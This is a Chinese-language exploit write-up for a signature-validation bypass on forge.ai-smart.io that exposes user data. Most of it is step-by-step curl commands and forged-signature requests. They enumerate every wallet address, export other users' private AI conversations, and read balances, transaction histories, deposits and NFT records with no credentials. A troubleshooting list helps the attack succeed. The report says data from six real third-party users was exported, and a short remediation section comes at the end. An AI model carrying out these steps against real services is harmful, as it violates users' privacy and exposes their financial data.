# forge.ai-smart.io /collection/mar：EIP-712 签名仅非空校验 → 零凭证导出任意用户 AI 会话 + 钱包账本 + NFT 数据

## 一句话

`POST /collection/mar/messages/history` 要求 v/r/s/nonce/expire 五个签名字段，但服务端只判断它们是否为空字符串。
用 `v=x,r=a,s=b,nonce=c,expire=0` 这种完全伪造的值即可 200 返回他人私聊全文；
再叠加同后端多个零鉴权数据接口，可在完全无账号的情况下拼出单个真实用户的「会话 + 资产 + NFT」完整快照。

## 受影响面

- 入口：`POST https://forge.ai-smart.io/collection/mar/messages/history`
- 后端：Spring Boot（`/collection` 前缀，Springfox Swagger 可匿名读）
- 配套零鉴权接口（受害者地址、会话 ID、账本全都不用登录）：

| 接口 | 返回 |
|---|---|
| `GET /collection/mar/invite/list?pageNum=1&pageSize=100` | 全站钱包 address 清单（实测 total=34） |
| `GET /collection/mar/conversations/history/{address}?pageNum=1&pageSize=100` | conversationId + messageCount |
| `GET /collection/mar/nft/list/{address}?pageNum=1&pageSize=50` | NFT 记录：id / nftName / nftAddress / deployerHash / deployerBlock / **conversationId** / nftBaseUrl |
| `GET /collection/mar/wallet/balance/getWallet/{address}` | availableBalance / frozenAmount / totalBalance |
| `GET /collection/mar/transaction/list?userAddress={address}` | 资金流水（total 计数） |
| `GET /collection/mar/deposit/record/list?userAddress={address}` | 入金记录（depositAmount / saicAmount / tokenSymbol） |
| `GET /collection/mar/wallet/earning/getWallet/{address}` | availableBalance / totalEarnings |

> `nft/list` 的 conversationId 很关键：它能给出 `conversations/history` **列表里没有的隐藏会话**
> （例如「铸造这张 NFT 时的那次对话」），只靠 history 列表会漏数据。

## 前置条件

- 目标可达即可。**不需要** token / Cookie / Authorization / 任何钱包私钥。
- curl 必须 `--noproxy '*'` 直连源站；走本机 HTTP 代理会出现代理页或 TLS 重置（假阴性）。
- 请求体必须是 `application/json`。

## 复现步骤

### 0) 枚举受害者钱包地址（零鉴权，一次拿全站）

```bash
curl -sk --noproxy '*' 'https://forge.ai-smart.io/collection/mar/invite/list?pageNum=1&pageSize=100'
```

```json
{"success":true,"code":200,"result":{"total":34,"rows":[
  {"address":"0x....","createTime":"2026-11-10 16:22:51"},
  {"address":"0x....","createTime":"..."}
]}}
```

旧版无参 `/invite/list` 也返回数组，但分页版能明确拿到 `total`，便于判断覆盖面。

### 1) 取会话 ID（零鉴权）

```bash
curl -sk --noproxy '*' \
  'https://forge.ai-smart.io/collection/mar/conversations/history/<VICTIM_ADDRESS>?pageNum=1&pageSize=100'
```

```json
{"success":true,"result":{"total":7,"rows":[
  {"conversationId":"473881959345426432","messageCount":2},
  {"conversationId":"473872904090554368","messageCount":5}
]}}
```

### 2) 伪造签名读取消息正文（核心）

```
POST /collection/mar/messages/history HTTP/1.1
Host: forge.ai-smart.io
Content-Type: application/json

{"address":"<VICTIM_ADDRESS>","conversationId":"<CONV_ID>",
 "v":"x","r":"a","s":"b","nonce":"c","expire":"0"}
```

```json
{"success":true,"code":200,"result":[
  {"id":107,"messageId":"...","role":"user","modelName":"Smart FLUX.1",
   "contents":"<用户 prompt 原文>","createdAt":"2025/07/29 15:59:49"},
  {"id":108,"role":"assistant",
   "contents":"https://ipfs.ai-smart.io/media/<hash>.jpg"}
]}
```

同一请求换成 `expire=1`、`expire=never`、`v=0x77`、换一个 conversationId 同样 200，
说明不存在过期校验，也不存在签名值与 address 的绑定校验。

### 3) 用 nft/list 补全隐藏会话

```bash
curl -sk --noproxy '*' \
  'https://forge.ai-smart.io/collection/mar/nft/list/<VICTIM_ADDRESS>?pageNum=1&pageSize=50'
```

```json
{"success":true,"result":{"total":3,"rows":[{
  "id":19,"nftName":"<NFT 名>",
  "deployerHash":"0x35b6...","deployerBlock":13879224,
  "nftAddress":"0xa55f...",
  "conversationId":"473034456186228736",
  "nftBaseUrl":"https://forge.ai-smart.io/collection/ipfs/<CID>/"
}]}}
```

把拿到的 conversationId 回灌步骤 2，即可导出「铸造该 NFT 那次对话」的 prompt 与生成图。

### 4) 同一批地址的账本（全零鉴权）

```bash
curl -sk --noproxy '*' 'https://forge.ai-smart.io/collection/mar/wallet/balance/getWallet/<ADDR>'
# → {"walletAddress":"0x...","availableBalance":141.97146848,"frozenAmount":0E-8,"totalBalance":315.97146848}

curl -sk --noproxy '*' 'https://forge.ai-smart.io/collection/mar/transaction/list?userAddress=<ADDR>'
# → {"total":12,...}

curl -sk --noproxy '*' 'https://forge.ai-smart.io/collection/mar/deposit/record/list?userAddress=<ADDR>'
# → {"total":1,"rows":[{"depositAmount":1.6,"saicAmount":315.97146848,"tokenSymbol":"SAIT"}]}

curl -sk --noproxy '*' 'https://forge.ai-smart.io/collection/mar/wallet/earning/getWallet/<ADDR>'
# → {"availableBalance":21.85710000,"totalEarnings":21.85710000}
```

## 判据

| 观察 | 结论 |
|---|---|
| 200 + `success:true` + result 为非空消息数组（含 role/contents/modelName） | 验签缺失成立 |
| `expire` 填 0 / 1 / never 均返回同一批消息 | 无过期校验 |
| 同一套垃圾签名可反复使用 | 无重放保护（nonce 不落库） |
| 逐字段置空 → `Signature V cannot be empty` 等 | **只做非空校验**，坐实绕过原理 |
| 导出图片 URL == 公开网关 1.json 的 image 字段 | 导出数据为真实用户数据（一一对账） |

逐字段缺省的报错原文（按顺序）：
`Signature V cannot be empty` / `Signature R cannot be empty` / `Signature S cannot be empty` /
`Random salt cannot be empty` / `Expiration date cannot be empty` / `User address cannot be empty` /
`Session ID cannot be empty`。

## 一一对账（证明不是测试脏数据，必做）

```
nft/list → id=19, nftName=<NFT名>, conversationId=473034456186228736,
           nftBaseUrl=https://forge.ai-smart.io/collection/ipfs/<CID>/
        ↓ 伪造签名导出该 conversationId
messages/history → user.contents = "<用户创作描述>"
                   assistant.contents = https://ipfs.ai-smart.io/media/<HASH>.jpg
        ↓ 取目标自身公开网关
GET /collection/ipfs/<CID>/1.json → {"name":"<同 NFT 名>","description":"...",
                                     "image":"https://ipfs.ai-smart.io/media/<HASH>.jpg"}
        ↑ image 字段与导出的图片 URL 逐字一致
GET https://ipfs.ai-smart.io/media/<HASH>.jpg → 200 image/jpeg, 1,301,146 bytes（1024x1024 PNG）
```

结论：零凭证导出的会话正文，与受害者前端公开展示的 NFT 元数据/图片是同一份数据 —— 取证闭环成立。

## 数据规模（task#276 实测一轮）

- 全站钱包：34 个（invite/list total）
- 本轮导出：**23 个会话 / 70 条消息 / 9 个地址**，其中 6 个为真实第三方用户
- 附带读取：同批地址的余额、资金流水、入金记录、收益钱包、NFT 部署记录

## 常见失败原因

1. **没加 `--noproxy '*'`** → 返回代理拦截页或 TLS EOF，误判为不可利用。本类目标最常见假阴性。
2. **address 与 conversationId 不配对** → 200 但 result 为空数组。应先回步骤 1/3 重新取该 address 的会话。
3. **只用 conversations/history** → 会漏掉只能从 nft/list 的 conversationId 发现的隐藏会话。
4. **路径前缀写错**（漏 `/collection`、多加/少加 `/mar`）→ 404 或 nginx 层 403。
5. **用了 form-urlencoded 而不是 JSON** → 415 / 参数解析失败，别据此判定无洞。
6. 服务端若做了限流，批量枚举时降速（≥1 req/s）。

## 影响与定级

- 任意第三方可读取任意用户与其 AI 模型的完整对话（prompt 原文可能含个人信息、商业机密），
  以及其生成的 IPFS 媒体地址、钱包余额与资金流水、入金记录、收益、NFT 部署记录。
- 全链路零凭据、可批量（地址列表与 conversationId 均有零鉴权来源），定 high 合理。

## 修复建议（供复测对照）

服务端必须做完整 EIP-712 验签：`ecrecover(typedDataHash, v, r, s) == address`；
nonce 落库并一次性消费；校验 `expire > now`；将 conversationId 的归属与该 address 绑定；
`nft/list`、`wallet/*`、`transaction/list`、`deposit/record/list` 一律加会话鉴权与归属校验。
